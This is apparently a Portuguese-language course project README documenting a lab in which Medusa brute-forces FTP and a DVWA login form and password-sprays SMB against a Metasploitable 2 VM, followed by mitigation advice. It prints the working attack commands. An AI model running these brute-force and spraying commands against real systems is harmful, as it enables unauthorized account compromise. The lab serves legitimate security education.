# 🔐 Laboratório de Ataques de Força Bruta com Kali Linux e Medusa

> Projeto prático desenvolvido para o desafio de código da DIO — simulação de ataques de força bruta em ambiente controlado, utilizando **Kali Linux**, **Medusa**, **Metasploitable 2** e **DVWA**.

⚠️ **Aviso legal e ético:** Todos os testes aqui documentados foram realizados **exclusivamente em laboratório isolado (rede host-only)**, contra máquinas virtuais propositalmente vulneráveis (Metasploitable 2 e DVWA), criadas para fins educacionais. Nenhum sistema de terceiros foi acessado. Realizar ataques de força bruta contra sistemas sem autorização explícita é crime (Lei 12.737/2012 no Brasil e legislações equivalentes em outros países).

---

## 📑 Índice

1. [Objetivo](#-objetivo)
2. [Ambiente de laboratório](#-ambiente-de-laboratório)
3. [Ferramentas utilizadas](#-ferramentas-utilizadas)
4. [Cenário 1 — Força bruta em FTP](#-cenário-1--força-bruta-em-ftp)
5. [Cenário 2 — Automação em formulário web (DVWA)](#-cenário-2--automação-em-formulário-web-dvwa)
6. [Cenário 3 — Password spraying em SMB](#-cenário-3--password-spraying-em-smb)
7. [Wordlists](#-wordlists)
8. [Resultados e validação de acesso](#-resultados-e-validação-de-acesso)
9. [Recomendações de mitigação](#-recomendações-de-mitigação)
10. [Aprendizados](#-aprendizados)
11. [Referências](#-referências)

---

## 🎯 Objetivo

Compreender na prática como funcionam ataques de força bruta e password spraying contra diferentes serviços (FTP, aplicação web e SMB), utilizando o Kali Linux e a ferramenta Medusa, e, a partir disso, propor medidas de mitigação e boas práticas de segurança.

---

## 🖥️ Ambiente de laboratório

| Máquina | Função | IP (rede host-only) |
|---|---|---|
| Kali Linux | Máquina atacante | 192.168.56.10 |
| Metasploitable 2 | Alvo (FTP, SMB, DVWA) | 192.168.56.20 |

**Configuração de rede:**
- Adaptador **Host-Only** configurado no VirtualBox (ex.: `vboxnet0`), isolando o laboratório da rede local/física.
- Conectividade validada com `ping` antes de iniciar os testes.

```bash
# No Kali, validação de conectividade com o alvo
ping -c 4 192.168.56.20
```

- Reconhecimento inicial dos serviços expostos no alvo:

```bash
nmap -sV -p21,22,139,445,80 192.168.56.20
```

---

## 🛠️ Ferramentas utilizadas

- **Kali Linux** — distribuição para testes de segurança/pentest.
- **Medusa** — ferramenta de força bruta paralela, suporta múltiplos protocolos (FTP, HTTP, SMB, SSH, etc).
- **Metasploitable 2** — VM intencionalmente vulnerável, usada como alvo.
- **DVWA (Damn Vulnerable Web Application)** — aplicação web vulnerável, rodando no Metasploitable 2, usada para simular ataque de login via formulário.
- **Nmap** — reconhecimento e enumeração de serviços/portas.
- **enum4linux** — enumeração de usuários via SMB.

---

## 🧨 Cenário 1 — Força bruta em FTP

**Objetivo:** testar a robustez de credenciais do serviço FTP do Metasploitable 2 (usuário conhecido: `msfadmin`).

```bash
medusa -h 192.168.56.20 -u msfadmin -P wordlists/passwords.txt -M ftp
```

Parâmetros:
- `-h` → host alvo
- `-u` → usuário único testado
- `-P` → arquivo de wordlist de senhas
- `-M` → módulo do protocolo (ftp)

Para testar múltiplos usuários simultaneamente:

```bash
medusa -h 192.168.56.20 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4
```

- `-U` → lista de usuários
- `-t` → número de threads paralelas

---

## 🌐 Cenário 2 — Automação em formulário web (DVWA)

**Objetivo:** automatizar tentativas de login na tela `login.php` do DVWA (nível de segurança configurado como *low*), explorando a ausência de proteção contra força bruta.

1. Acessar o DVWA em `http://192.168.56.20/dvwa/login.php` e, com o Burp/navegador, capturar o corpo da requisição POST para identificar os campos (`username`, `password`, `Login`) e a mensagem de erro retornada em caso de falha (ex.: *"Login failed"*).

2. Executar o Medusa com o módulo `web-form`:

```bash
medusa -h 192.168.56.20 \
  -u admin -P wordlists/passwords.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m FORM-DATA:"username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Login failed"
```

Parâmetros específicos do módulo `web-form`:
- `FORM` → caminho da página de login
- `FORM-DATA` → corpo da requisição, com os campos a serem preenchidos
- `DENY-SIGNAL` → string que identifica tentativa falha (usada pelo Medusa para diferenciar sucesso/falha)

> 💡 É necessário manter os cookies de sessão do DVWA (`PHPSESSID` + token CSRF, quando o nível de segurança não é *low*) para que o ataque funcione — por isso o cenário didático usa o nível *low*, que não exige token.

---

## 🪟 Cenário 3 — Password spraying em SMB com enumeração de usuários

**Objetivo:** enumerar usuários válidos via SMB e, em seguida, testar uma única senha comum contra todos eles (técnica de *password spraying*, que reduz o risco de bloqueio de conta por tentativas repetidas no mesmo usuário).

1. Enumeração de usuários:

```bash
enum4linux -U 192.168.56.20 | tee enum4linux_output.txt
```

2. Extração dos nomes de usuário para uma wordlist (`wordlists/smb_users.txt`).

3. Password spraying com Medusa (uma senha, vários usuários):

```bash
medusa -h 192.168.56.20 -U wordlists/smb_users.txt -p "senha123" -M smbnt
```

- `-p` → uma única senha testada contra todos os usuários da lista (`-U`)
- `-M smbnt` → módulo SMB do Medusa

---

## 📋 Wordlists

Wordlists de exemplo (propositalmente simples, apenas para fins didáticos) estão na pasta [`/wordlists`](./wordlists):

- `users.txt` — usuários comuns de teste
- `passwords.txt` — senhas fracas/comuns
- `smb_users.txt` — usuários enumerados via SMB (exemplo)

---

## ✅ Resultados e validação de acesso

- Documentar aqui, com capturas de tela (pasta `/images`), as credenciais obtidas com sucesso em cada cenário.
- Validar o acesso obtido (ex.: login via `ftp 192.168.56.20`, login no DVWA com a credencial encontrada, acesso via `smbclient` com a conta e senha descobertas).
- Registrar o tempo aproximado gasto em cada ataque e o tamanho da wordlist utilizada, para ilustrar a relação entre complexidade de senha e tempo de quebra.

---

## 🛡️ Recomendações de mitigação

| Serviço | Vulnerabilidade observada | Mitigação recomendada |
|---|---|---|
| FTP | Sem bloqueio de tentativas, senhas fracas | Desativar FTP anônimo/sem criptografia, usar SFTP, políticas de senha forte, bloqueio após N tentativas (fail2ban) |
| Web (DVWA) | Sem CAPTCHA, sem limite de tentativas, sem MFA | Implementar rate limiting, CAPTCHA, bloqueio progressivo de IP/conta, autenticação multifator |
| SMB | Enumeração de usuários exposta, senhas fracas/reutilizadas | Desativar enumeração anônima (RestrictAnonymous), política de senha forte, bloqueio de conta, segmentação de rede, monitoramento de tentativas falhas |
| Geral | Ausência de monitoramento | Implementar SIEM/log centralizado, alertas para múltiplas falhas de autenticação, autenticação multifator (MFA) em todos os serviços críticos |

---

## 📚 Aprendizados

- Como configurar um laboratório isolado (host-only) para testes de segurança de forma segura e ética.
- Diferenças práticas entre força bruta tradicional e password spraying.
- Como o Medusa lida com diferentes protocolos (FTP, formulário web, SMB) através de seus módulos.
- A importância de medidas simples (rate limiting, MFA, políticas de senha) para mitigar esse tipo de ataque.

---

## 🔗 Referências

- Documentação oficial do [Medusa](https://github.com/jmk-foofus/medusa)
- [Metasploitable 2](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [DVWA](https://github.com/digininja/DVWA)
- Curso "Explorando Vulnerabilidades em Redes com Kali Linux" — DIO

---

## 👤 Autor

Desafio de projeto desenvolvido como parte da trilha de segurança da informação da [DIO](https://www.dio.me/).
